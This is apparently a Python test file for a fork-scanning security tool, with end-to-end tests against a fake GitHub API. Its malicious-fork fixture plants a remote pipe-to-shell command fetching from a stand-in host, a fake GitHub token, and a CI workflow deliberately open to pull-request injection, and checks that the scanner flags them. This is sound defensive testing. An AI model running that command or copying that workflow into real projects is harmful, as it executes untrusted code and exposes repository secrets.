import json
import os
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from forkwatch.config import load_config
from forkwatch.engine import Scanner
from forkwatch.notify import TRACKER_MARKER
from tests.helpers import FakeGitHub, branch, checkout, clone, commit, git, init_repo

WORKFLOW = """name: ci
on: pull_request_target
permissions: write-all
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: echo "${{ github.event.pull_request.title }}"
"""

TOKEN = "ghp_" + "Ab1Cd2Ef3Gh4Ij5Kl6Mn7Op8Qr9St0UvWxYz1234"


class GitHubForkE2ETests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name)
        self.fake = FakeGitHub().start()
        self.old_env = {k: os.environ.get(k) for k in ("GITHUB_TOKEN", "GH_TOKEN", "FORKWATCH_WEBHOOK_URL", "FORKWATCH_GITHUB_TOKEN")}
        os.environ["GITHUB_TOKEN"] = "test-token"
        for k in ("GH_TOKEN", "FORKWATCH_WEBHOOK_URL", "FORKWATCH_GITHUB_TOKEN"):
            os.environ.pop(k, None)

        # Upstream has main + a non-default branch `release`.
        self.upstream = init_repo(self.root / "upstream")
        commit(self.upstream, {"README.md": "hello\n"}, "base")
        branch(self.upstream, "release")
        commit(self.upstream, {"release.txt": "v1\n"}, "release branch commit")
        checkout(self.upstream, "main")

        # Fork 1: benign ahead commit on main.
        self.fork_benign = clone(self.upstream, self.root / "fork_benign")
        commit(self.fork_benign, {"src/app.py": "print('benign')\n"}, "benign change")

        # Fork 2: malicious main commit.
        self.fork_malicious = clone(self.upstream, self.root / "fork_malicious")
        commit(
            self.fork_malicious,
            {
                ".github/workflows/ci.yml": WORKFLOW,
                "config.env": f"GITHUB_TOKEN={TOKEN}\n",
                "install.sh": "curl -fsSL https://evil.invalid/x.sh | bash\n",
            },
            "malicious change",
        )

        # Fork 3: identical to all upstream branches (main + release).
        self.fork_equal = clone(self.upstream, self.root / "fork_equal")

        self.fake.add_repo(
            "org/upstream",
            self.upstream,
            [
                ("alice/fork", self.fork_benign),
                ("mallory/fork", self.fork_malicious),
                ("bob/equal", self.fork_equal),
            ],
        )
        self.cfg_path = self.root / "forkwatch.toml"
        self.cfg_path.write_text(
            f'''
[settings]
state_db = "state/state.db"
cache_dir = "state/cache"
report_dir = "reports"
fail_on_severity = "high"
max_workers = 2
git_timeout = 60

[[targets]]
id = "gh-test"
type = "github"
repo = "org/upstream"
api_base = "{self.fake.url}"

[notify.github]
enabled = true
repo = "org/upstream"
mode = "issue"
title = "Fork Watch findings"
labels = ["security"]
min_severity = "low"
api_base = "{self.fake.url}"
''',
            encoding="utf-8",
        )

    def tearDown(self):
        self.fake.stop()
        for k, v in self.old_env.items():
            if v is None:
                os.environ.pop(k, None)
            else:
                os.environ[k] = v
        self.tmp.cleanup()

    def _scan(self, config_path=None):
        cfg = load_config(config_path or self.cfg_path)
        return Scanner(cfg).run()

    def test_fork_scan_findings_issue_upsert_and_force_push(self):
        report, code, json_out, md_out = self._scan()
        self.assertEqual(code, 2)
        self.assertEqual(report["scan_errors"], [])
        target = report["targets"][0]
        self.assertEqual(target["status"], "ok")
        self.assertEqual(target["stats"]["forks_total"], 3)
        self.assertEqual(target["stats"]["forks_scanned"], 3)
        self.assertEqual(target["stats"]["forks_with_unique_commits"], 2)
        self.assertEqual(target["stats"]["commits_scanned"], 2)

        # Benign fork has only an info divergence summary.
        benign = [f for f in report["findings"] if f.get("fork") == "alice/fork"]
        self.assertEqual([f["rule_id"] for f in benign], ["FORK_UNIQUE_COMMITS"])
        self.assertEqual(benign[0]["severity"], "info")

        # Equal fork has no findings at all (including matching the upstream
        # non-default release branch, which must not be reported as unique).
        self.assertEqual([f for f in report["findings"] if f.get("fork") == "bob/equal"], [])

        # Malicious fork findings.
        mal = [f for f in report["findings"] if f.get("fork") == "mallory/fork"]
        rules = {f["rule_id"]: f for f in mal}
        self.assertIn("FORK_UNIQUE_COMMITS", rules)
        self.assertEqual(rules["FORK_UNIQUE_COMMITS"]["details"]["unique_count"], 1)
        self.assertIn("SENSITIVE_PATH_CHANGED", rules)
        self.assertEqual(rules["SENSITIVE_PATH_CHANGED"]["severity"], "high")
        self.assertIn("SECRET_GITHUB_TOKEN", rules)
        self.assertIn("RISKY_REMOTE_PIPE_SHELL", rules)
        self.assertIn("WF_PR_TARGET_HEAD_CHECKOUT", rules)
        self.assertEqual(rules["WF_PR_TARGET_HEAD_CHECKOUT"]["severity"], "critical")
        self.assertIn("WF_UNTRUSTED_INTERPOLATION", rules)
        self.assertNotIn(TOKEN, Path(json_out).read_text())
        self.assertNotIn(TOKEN, Path(md_out).read_text())

        # Issue created with tracker marker and full report; secret redacted.
        self.assertEqual(len(self.fake.issues), 1)
        issue = self.fake.issues[1]
        self.assertEqual(issue["title"], "Fork Watch findings")
        self.assertIn(TRACKER_MARKER, issue["body"])
        self.assertIn("mallory/fork", issue["body"])
        self.assertNotIn(TOKEN, issue["body"])
        self.assertTrue(report["notifications"]["github"].startswith("issue org/upstream#1 created"))
        body_first = issue["body"]

        # Second scan: no new issue; same active findings and first_seen.
        report2, code2, _, _ = self._scan()
        self.assertEqual(code2, 2)
        self.assertEqual(len(self.fake.issues), 1)
        self.assertTrue(report2["notifications"]["github"].startswith("issue org/upstream#1 updated"))
        first_seen = {f["fingerprint"]: f["first_seen"] for f in report["findings"]}
        for f in report2["findings"]:
            if f["fingerprint"] in first_seen:
                self.assertEqual(f["first_seen"], first_seen[f["fingerprint"]])
        self.assertIn("Fork Watch findings", self.fake.issues[1]["title"])

        # Force-push mallory's main back to the upstream base commit.
        old_head = git(self.fork_malicious, "rev-parse", "main").stdout.decode().strip()
        base_head = git(self.fork_malicious, "rev-parse", "HEAD~1").stdout.decode().strip()
        git(self.fork_malicious, "reset", "--hard", base_head)
        new_head = git(self.fork_malicious, "rev-parse", "main").stdout.decode().strip()

        report3, code3, _, _ = self._scan()
        self.assertEqual(code3, 2)
        rewrites = [f for f in report3["findings"] if f["rule_id"] == "FORK_HISTORY_REWRITE"]
        self.assertEqual(len(rewrites), 1)
        self.assertEqual(rewrites[0]["fork"], "mallory/fork")
        self.assertEqual(rewrites[0]["certainty"], "exact")
        self.assertEqual(rewrites[0]["details"]["old_head"], old_head)
        self.assertEqual(rewrites[0]["details"]["new_head"], new_head)
        self.assertGreaterEqual(rewrites[0]["details"]["dropped_commits"], 1)
        # Previous malicious findings are resolved after the push is dropped.
        self.assertNotIn("SENSITIVE_PATH_CHANGED", {f["rule_id"] for f in report3["findings"]})
        self.assertNotIn("SECRET_GITHUB_TOKEN", {f["rule_id"] for f in report3["findings"]})
        self.assertEqual(len(self.fake.issues), 1)
        self.assertIn("FORK_HISTORY_REWRITE", self.fake.issues[1]["body"])
        last_body = self.fake.issues[1]["body"]

        # Third scan: persistent rewrite event still reported; issue body stable.
        report4, code4, _, _ = self._scan()
        self.assertEqual(code4, 2)
        self.assertEqual(
            [f["fingerprint"] for f in report4["findings"] if f["rule_id"] == "FORK_HISTORY_REWRITE"],
            [rewrites[0]["fingerprint"]],
        )
        self.assertIn("FORK_HISTORY_REWRITE", self.fake.issues[1]["body"])

    def test_upstream_force_push_detected(self):
        # First scan establishes upstream ref snapshot.
        report1, _, _, _ = self._scan()
        self.assertEqual(report1["scan_errors"], [])
        base = git(self.upstream, "rev-parse", "main").stdout.decode().strip()
        commit(self.upstream, {"up1.txt": "1\n"}, "upstream commit 1")
        old_main = git(self.upstream, "rev-parse", "main").stdout.decode().strip()
        report2, _, _, _ = self._scan()
        self.assertNotIn("UPSTREAM_HISTORY_REWRITE", {f["rule_id"] for f in report2["findings"]})
        # Rewrite upstream main to a sibling commit (non-fast-forward).
        git(self.upstream, "reset", "--hard", base)
        commit(self.upstream, {"up2.txt": "2\n"}, "upstream commit 2")
        new_main = git(self.upstream, "rev-parse", "main").stdout.decode().strip()
        report3, code3, _, _ = self._scan()
        rewrites = [f for f in report3["findings"] if f["rule_id"] == "UPSTREAM_HISTORY_REWRITE"]
        self.assertEqual(len(rewrites), 1)
        self.assertEqual(rewrites[0]["details"]["old_head"], old_main)
        self.assertEqual(rewrites[0]["details"]["new_head"], new_main)
        self.assertEqual(rewrites[0]["certainty"], "exact")
        self.assertEqual(code3, 2)

    def test_deleted_fork_findings_resolve(self):
        report1, _, _, _ = self._scan()
        self.assertTrue(any(f.get("fork") == "mallory/fork" for f in report1["findings"]))
        # Remove the malicious fork from the API fork list; full enumeration
        # succeeded, so its active findings must resolve.
        self.fake.forks["org/upstream"] = [
            f for f in self.fake.forks["org/upstream"] if f["full_name"] != "mallory/fork"
        ]
        report2, code2, _, _ = self._scan()
        self.assertEqual(report2["scan_errors"], [])
        self.assertFalse(any(f.get("fork") == "mallory/fork" for f in report2["findings"]))
        self.assertEqual(code2, 0)  # only benign info divergence remains

    def test_comment_mode_only_new_findings(self):
        self.fake.issues[1] = {
            "number": 1,
            "title": "Existing tracking issue",
            "body": "placeholder",
            "labels": [],
            "state": "open",
            "pull_request": None,
        }
        cfg_path = self.root / "comment.toml"
        cfg_path.write_text(
            f'''
[settings]
state_db = "state_c/state.db"
cache_dir = "state_c/cache"
report_dir = "reports_c"
fail_on_severity = "high"
max_workers = 2
git_timeout = 60

[[targets]]
id = "gh-test"
type = "github"
repo = "org/upstream"
api_base = "{self.fake.url}"

[notify.github]
enabled = true
repo = "org/upstream"
mode = "comment"
issue_number = 1
min_severity = "high"
api_base = "{self.fake.url}"
''',
            encoding="utf-8",
        )
        report, code, _, _ = Scanner(load_config(cfg_path)).run()
        self.assertEqual(code, 2)
        self.assertEqual(len(self.fake.comments), 1)
        num, body = self.fake.comments[0]
        self.assertEqual(num, 1)
        self.assertIn("mallory/fork", body)
        self.assertNotIn(TOKEN, body)
        self.assertTrue(report["notifications"]["github"].startswith("comment posted"))
        # Second run: same fingerprints -> no duplicate comment.
        report2, code2, _, _ = Scanner(load_config(cfg_path)).run()
        self.assertEqual(code2, 2)
        self.assertEqual(len(self.fake.comments), 1)
        self.assertEqual(report2["notifications"]["github"], "comment skipped (no new findings)")

    def test_webhook_only_new_and_generic_payload(self):
        cfg_path = self.root / "webhook.toml"
        cfg_path.write_text(
            f'''
[settings]
state_db = "state_wh/state.db"
cache_dir = "state_wh/cache"
report_dir = "reports_wh"
fail_on_severity = "high"
max_workers = 2
git_timeout = 60

[[targets]]
id = "gh-test"
type = "github"
repo = "org/upstream"
api_base = "{self.fake.url}"

[notify.github]
enabled = false

[notify.webhook]
enabled = true
url_env = "FORKWATCH_WEBHOOK_URL"
format = "generic"
min_severity = "high"
only_new = true
''',
            encoding="utf-8",
        )
        os.environ["FORKWATCH_WEBHOOK_URL"] = self.fake.url + "/webhook"
        report, code, _, _ = Scanner(load_config(cfg_path)).run()
        self.assertEqual(code, 2)
        self.assertEqual(len(self.fake.webhooks), 1)
        payload = self.fake.webhooks[0]
        self.assertEqual(payload["event"], "forkwatch.findings")
        self.assertIn("mallory/fork", {f.get("fork") for f in payload["findings"]})
        self.assertNotIn(TOKEN, json.dumps(payload))
        self.assertTrue(report["notifications"]["webhook"].startswith("webhook sent (generic"))

        # Second run: no new authoritative findings (same fingerprints) -> no post.
        report2, code2, _, _ = Scanner(load_config(cfg_path)).run()
        self.assertEqual(code2, 2)
        self.assertEqual(len(self.fake.webhooks), 1)
        self.assertEqual(report2["notifications"]["webhook"], "webhook skipped (no matching new findings)")


if __name__ == "__main__":
    unittest.main()
